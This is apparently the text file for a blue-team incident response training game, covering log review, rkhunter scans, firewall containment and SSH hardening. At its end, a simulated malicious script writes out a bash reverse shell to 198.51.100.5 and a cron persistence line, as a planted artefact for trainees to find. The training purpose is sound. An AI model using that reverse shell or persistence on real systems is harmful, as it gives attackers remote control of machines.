### Blue Team Story - Chapter Texts

chapter-blue-team-detection = Detection
    .summary = Detect suspicious activity by reviewing system logs and monitoring tools.

chapter-blue-team-investigation = Investigation
    .summary = Use rkhunter to investigate the system for rootkits and malware.

chapter-blue-team-containment = Containment
    .summary = Contain the threat by isolating the compromised system.

chapter-blue-team-hardening = Hardening
    .summary = Harden the system against future attacks.

## Chapter 1: Detection

blue-team-detection-welcome-txt = 
  =================================================================================
  BLUE TEAM OPERATION - INCIDENT DETECTION
  =================================================================================
  
  Mission: Monitor the system for suspicious activity and detect potential
  security incidents.
  
  You are the security analyst responsible for monitoring blueshield.internal
  (192.0.2.32). Recent logs show suspicious activity that may indicate an
  ongoing attack.
  
  Your objective: Review system logs to identify and document suspicious events.
  
  Available tools: journalctl, cat, grep, less
  
  Start by reading the incident log template: cat incident-log.md
  =================================================================================

blue-team-detection = Detection
    .summary = Review system logs to detect suspicious activity. Identify potential security incidents from log entries.

blue-team-detection-welcome = 
  You are the security analyst. Your first task is to monitor the system
  for suspicious activity.
  
  Review the logs in /var/log/ to identify:
  - Failed login attempts
  - Successful unauthorized access
  - Suspicious processes
  - Unusual network activity
  
  Document all suspicious findings in incident-log.md

blue-team-detection-hint-1 = Check authentication logs: cat /var/log/auth.log
blue-team-detection-hint-2 = Check system logs: cat /var/log/syslog
blue-team-detection-hint-3 = Search for specific patterns: grep "Failed password" /var/log/auth.log

blue-team-detection-step-welcome = Welcome to detection phase
blue-team-detection-step-check-logs = Check system logs for suspicious activity
blue-team-detection-step-identify-threats = Identify potential threats from logs
blue-team-detection-step-document = Document findings in incident-log.md
blue-team-detection-step-end = Detection complete

blue-team-detection-step-welcome-ok = Detection phase started.
blue-team-detection-step-check-logs-ok = You have checked the system logs.
blue-team-detection-step-identify-threats-ok = You have identified threats.
blue-team-detection-step-document-ok = You have documented your findings.
blue-team-detection-step-end-ok = Detection complete!

blue-team-detection-debrief = 
  Detection Phase Complete
  ========================
  
  You have successfully completed the detection phase. You should have:
  
  1. Reviewed /var/log/auth.log and /var/log/syslog
  2. Identified suspicious activity including:
     - Multiple failed SSH login attempts from 198.51.100.5
     - Successful SSH login for user 'hacker' from 198.51.100.5
     - Suspicious cron job execution
     - Suspicious service started
  3. Documented your findings in incident-log.md
  
  Key Indicators of Compromise (IOCs) you may have found:
  - Source IP: 198.51.100.5
  - Suspicious username: hacker
  - Suspicious process: /tmp/.malicious_script.sh
  - Unusual cron job: /tmp/.malicious_script.sh
  
  In the next phase, you will use rkhunter to perform a more thorough
  investigation of the system.

## Chapter 2: Investigation

blue-team-investigation-welcome-txt = 
  =================================================================================
  BLUE TEAM OPERATION - INCIDENT INVESTIGATION
  =================================================================================
  
  Based on your log analysis, there is strong evidence of a compromise.
  Now you need to perform a thorough investigation of the system.
  
  Use rkhunter to check for:
  - Rootkits
  - Suspicious files
  - Unauthorized user accounts
  - Modified system binaries
  - Suspicious network connections
  
  Run rkhunter as root to perform a comprehensive scan.
  
  =================================================================================

blue-team-investigation = Investigation
    .summary = Use rkhunter to investigate the system for rootkits, malware, and other indicators of compromise.

blue-team-investigation-welcome = 
  You are in the investigation phase. Use rkhunter to perform a comprehensive
  scan of the system for indicators of compromise.
  
  Steps:
  1. Run rkhunter as root: sudo rkhunter --check
  2. Review the scan results
  3. Investigate any warnings or suspicious findings
  4. Document your investigation in scan-results.md

blue-team-investigation-hint-1 = Run rkhunter scan: sudo rkhunter --check
blue-team-investigation-hint-2 = Check for suspicious files: ls -la /tmp/
blue-team-investigation-hint-3 = Check for suspicious users: grep hacker /etc/passwd

blue-team-investigation-step-welcome = Welcome to investigation phase
blue-team-investigation-step-run-scan = Run rkhunter scan
blue-team-investigation-step-analyze-results = Analyze the scan results
blue-team-investigation-step-document = Document investigation findings
blue-team-investigation-step-end = Investigation complete

blue-team-investigation-step-welcome-ok = Investigation phase started.
blue-team-investigation-step-run-scan-ok = You have run the rkhunter scan.
blue-team-investigation-step-analyze-results-ok = You have analyzed the results.
blue-team-investigation-step-document-ok = You have documented your findings.
blue-team-investigation-step-end-ok = Investigation complete!

blue-team-investigation-debrief = 
  Investigation Phase Complete
  ==============================
  
  You have successfully completed the investigation phase. You should have:
  
  1. Run rkhunter as root
  2. Reviewed the scan results which identified:
     - Root login allowed in SSH configuration
     - Suspicious process: /tmp/.malicious_script.sh
     - Suspicious file: /tmp/.hacker
     - Suspicious user account: hacker
     - Suspicious listening port: 31337 (backdoor)
  3. Documented your investigation findings
  
  The rkhunter scan confirmed that the system has been compromised with:
  - A backdoor installed on port 31337
  - A malicious user account (hacker)
  - Suspicious files in /tmp/
  - A malicious cron job
  
  In the next phase, you will take steps to contain the threat and
  prevent further damage.

## Chapter 3: Containment

blue-team-containment-welcome-txt = 
  =================================================================================
  BLUE TEAM OPERATION - THREAT CONTAINMENT
  =================================================================================
  
  The investigation has confirmed that blueshield.internal has been compromised.
  Your priority now is to contain the threat and prevent further damage.
  
  Containment steps:
  1. Isolate the compromised system from the network
  2. Remove the attacker's access
  3. Stop malicious processes
  4. Remove malicious files
  5. Verify the system is no longer compromised
  
  Use ufw and fail2ban to help contain the threat.
  
  =================================================================================

blue-team-containment = Containment
    .summary = Contain the threat by isolating the compromised system, removing attacker access, and stopping malicious processes.

blue-team-containment-welcome = 
  You are in the containment phase. Your objective is to stop the attack
  and prevent further damage to the system.
  
  Steps:
  1. Enable the firewall: sudo ufw enable
  2. Block the attacker's IP: sudo ufw deny from 198.51.100.5
  3. Enable fail2ban: sudo systemctl enable --now fail2ban
  4. Remove the hacker user account: sudo userdel hacker
  5. Remove suspicious files from /tmp/
  6. Document your containment actions

blue-team-containment-hint-1 = Enable firewall: sudo ufw enable
blue-team-containment-hint-2 = Block attacker IP: sudo ufw deny from 198.51.100.5
blue-team-containment-hint-3 = Enable fail2ban: sudo systemctl enable --now fail2ban
blue-team-containment-hint-4 = Remove hacker account: sudo userdel hacker

blue-team-containment-step-welcome = Welcome to containment phase
blue-team-containment-step-isolate = Isolate the compromised system
blue-team-containment-step-remove-threats = Remove attacker access and malicious files
blue-team-containment-step-verify = Verify the system is contained
blue-team-containment-step-document = Document containment actions
blue-team-containment-step-end = Containment complete

blue-team-containment-step-welcome-ok = Containment phase started.
blue-team-containment-step-isolate-ok = You have isolated the system.
blue-team-containment-step-remove-threats-ok = You have removed threats.
blue-team-containment-step-verify-ok = You have verified containment.
blue-team-containment-step-document-ok = You have documented your actions.
blue-team-containment-step-end-ok = Containment complete!

blue-team-containment-debrief = 
  Containment Phase Complete
  ============================
  
  You have successfully completed the containment phase. You should have:
  
  1. Enabled the firewall (ufw)
  2. Blocked the attacker's IP address (198.51.100.5)
  3. Enabled fail2ban to prevent brute force attacks
  4. Removed the hacker user account
  5. Removed suspicious files from /tmp/
  6. Documented your containment actions
  
  These steps have contained the immediate threat and prevented the attacker
  from causing further damage. However, the system is still vulnerable to
  similar attacks in the future.
  
  In the next phase, you will harden the system to prevent future compromises.

## Chapter 4: Hardening

blue-team-hardening-welcome-txt = 
  =================================================================================
  BLUE TEAM OPERATION - SYSTEM HARDENING
  =================================================================================
  
  Now that the immediate threat has been contained, you need to harden the
  system to prevent future attacks.
  
  Hardening steps:
  1. Update all installed packages
  2. Configure SSH securely
  3. Configure firewall rules
  4. Enable automatic security updates
  5. Run a final scan to verify the system is secure
  
  =================================================================================

blue-team-hardening = Hardening
    .summary = Harden the system by updating packages, configuring secure settings, and verifying the system is protected against future attacks.

blue-team-hardening-welcome = 
  You are in the hardening phase. Your objective is to secure the system
  against future attacks.
  
  Steps:
  1. Update all packages: sudo apt update && sudo apt upgrade
  2. Configure SSH to disable root login
  3. Configure firewall to allow only necessary ports
  4. Enable fail2ban for SSH protection
  5. Run rkhunter again to verify the system is clean
  6. Document your hardening steps

blue-team-hardening-hint-1 = Update packages: sudo apt update && sudo apt upgrade
blue-team-hardening-hint-2 = Configure SSH: sudo nano /etc/ssh/sshd_config
blue-team-hardening-hint-3 = Configure firewall: sudo ufw allow 22,80,443
blue-team-hardening-hint-4 = Run final scan: sudo rkhunter --check

blue-team-hardening-step-welcome = Welcome to hardening phase
blue-team-hardening-step-update = Update system packages
blue-team-hardening-step-configure = Configure secure settings
blue-team-hardening-step-verify = Verify system is secure
blue-team-hardening-step-document = Document hardening steps
blue-team-hardening-step-end = Hardening complete

blue-team-hardening-step-welcome-ok = Hardening phase started.
blue-team-hardening-step-update-ok = You have updated the packages.
blue-team-hardening-step-configure-ok = You have configured secure settings.
blue-team-hardening-step-verify-ok = You have verified the system is secure.
blue-team-hardening-step-document-ok = You have documented your steps.
blue-team-hardening-step-end-ok = Hardening complete!

blue-team-hardening-debrief = 
  Hardening Phase Complete
  ========================
  
  Congratulations! You have completed the Blue Team incident response simulation.
  
  You should have:
  1. Updated all installed packages to their latest versions
  2. Configured SSH to disable root login
  3. Configured the firewall to allow only necessary ports (22, 80, 443)
  4. Enabled fail2ban for SSH protection
  5. Run a final rkhunter scan to verify the system is clean
  6. Documented all your hardening steps
  
  Key Lessons Learned:
  - Detection: Monitoring logs is essential for identifying attacks
  - Investigation: Tools like rkhunter help identify indicators of compromise
  - Containment: Quick action can prevent further damage
  - Hardening: Proactive security measures prevent future attacks
  
  The system should now be secure against the types of attacks that were
  used in the Red Team simulation.
  
  REMEMBER: Security is an ongoing process. Regular monitoring, updating,
  and testing are essential to maintain a secure environment.

## Common Messages

blue-team-incident-log-md = 
  # Incident Log
  
  ## Initial Detection
  - Date: {{date}}
  - Analyst: {{user}}
  - System: blueshield.internal (192.0.2.32)
  
  ## Suspicious Activity Detected
  
  ### Authentication Logs (/var/log/auth.log)      [[Document suspicious SSH login attempts here]]
  ### System Logs (/var/log/syslog)      [[Document suspicious system events here]]
  ## Indicators of Compromise (IOCs)
  - Source IPs:
  - Usernames:
  - Files:
  - Processes:
  - Network connections:
  
  ## Actions Taken    [[Document actions taken in response]]
blue-team-scan-results-md = 
  # RKHunter Scan Results
  
  ## Scan Summary
  - Date: {{date}}
  - Analyst: {{user}}
  - System: blueshield.internal (192.0.2.32)
  
  ## Findings
  
  ### Warnings      [[List all warning findings from rkhunter scan]]
  ### Suspicious Items      [[List all suspicious findings from rkhunter scan]]
  ### Clean Items      [[List all clean findings from rkhunter scan]]
  ## Analysis      [[Analyze the findings and their significance]]
  ## Recommendations    [[Provide recommendations based on findings]]
blue-team-containment-steps-md = 
  # Containment Steps
  
  ## Immediate Actions
  - Date: {{date}}
  - Analyst: {{user}}
  - System: blueshield.internal (192.0.2.32)
  
  ## Actions Taken
  
  ### Network Isolation      [[Document network isolation steps]]
  ### Access Removal      [[Document steps to remove attacker access]]
  ### Malware Removal      [[Document steps to remove malicious files and processes]]
  ## Verification    [[Document verification that the system is contained]]
blue-team-hardening-report-md = 
  # System Hardening Report
  
  ## Executive Summary
  
  System: blueshield.internal (192.0.2.32)
  Date: {{date}}
  Analyst: {{user}}
  
  Following a security incident, the system has been hardened to prevent
  future compromises. This report documents the hardening measures implemented.
  
  ## Hardening Measures
  
  ### Package Updates
  All installed packages have been updated to their latest secure versions:
  - nginx: Updated to 1.18.0-6
  - openssh-server: Updated to 8.9p1-3
  
  ### SSH Configuration
  - Root login disabled
  - Password authentication: [[configured/disabled]]
  - SSH protocol version: 2
  
  ### Firewall Configuration
  - UFW enabled
  - Allowed ports: 22 (SSH), 80 (HTTP), 443 (HTTPS)
  - Blocked IPs: 198.51.100.5
  
  ### Intrusion Prevention
  - fail2ban enabled for SSH protection
  - Automatic banning of brute force attempts
  
  ### Verification
  - RKHunter scan: All checks passed (0 warnings)
  - System logs: No suspicious activity detected
  
  ## Recommendations
  
  1. **Monitoring**: Implement continuous monitoring for suspicious activity
  2. **Backups**: Ensure regular backups are being performed
  3. **Testing**: Conduct regular penetration tests to identify vulnerabilities
  4. **Training**: Provide security awareness training for all users
  5. **Incident Response**: Document and test incident response procedures
  
  ## Conclusion
  
  The system has been successfully hardened against the types of attacks
  that were identified during the security incident. However, security is
  an ongoing process that requires continuous monitoring and updating.
  
  Regular security audits and penetration tests are recommended to maintain
  the security posture of the system.

## Log Files

blue-team-auth-log = 
  Jan 15 10:00:00 blueshield sshd[1234]: Failed password for root from 198.51.100.5 port 12345 ssh2
  Jan 15 10:01:00 blueshield sshd[1234]: Failed password for admin from 198.51.100.5 port 12346 ssh2
  Jan 15 10:02:00 blueshield sshd[1234]: Failed password for user from 198.51.100.5 port 12347 ssh2
  Jan 15 10:03:00 blueshield sshd[1234]: Failed password for test from 198.51.100.5 port 12348 ssh2
  Jan 15 10:04:00 blueshield sshd[1234]: Failed password for guest from 198.51.100.5 port 12349 ssh2
  Jan 15 10:05:00 blueshield sshd[1235]: Accepted password for hacker from 198.51.100.5 port 12350 ssh2
  Jan 15 10:05:01 blueshield su[1236]: Session opened for user hacker by (uid=0)
  Jan 15 10:05:02 blueshield su[1236]: Session closed for user hacker

blue-team-syslog = 
  Jan 15 10:00:00 blueshield systemd[1]: Started SSH service
  Jan 15 10:05:00 blueshield sshd[1235]: Accepted password for hacker from 198.51.100.5 port 12350 ssh2
  Jan 15 10:06:00 blueshield systemd[1]: Started suspicious service
  Jan 15 10:06:01 blueshield cron[1237]: (hacker) CMD (/tmp/.malicious_script.sh)
  Jan 15 10:06:02 blueshield kernel: [12345.678] Backdoor listener started on port 31337

blue-team-hacker-file = 
  This file was created by an attacker.
  It contains malicious scripts and tools.
  
  WARNING: This is a simulated malicious file for educational purposes only.

blue-team-malicious-script = 
  #!/bin/bash
  # Malicious script installed by attacker
  
  # Reverse shell to attacker's system
  bash -i >& /dev/tcp/198.51.100.5/4444 0>&1
  
  # Persistence mechanism
  echo "* * * * * /tmp/.malicious_script.sh" | crontab -
  
  # WARNING: This is a simulated malicious script for educational purposes only.
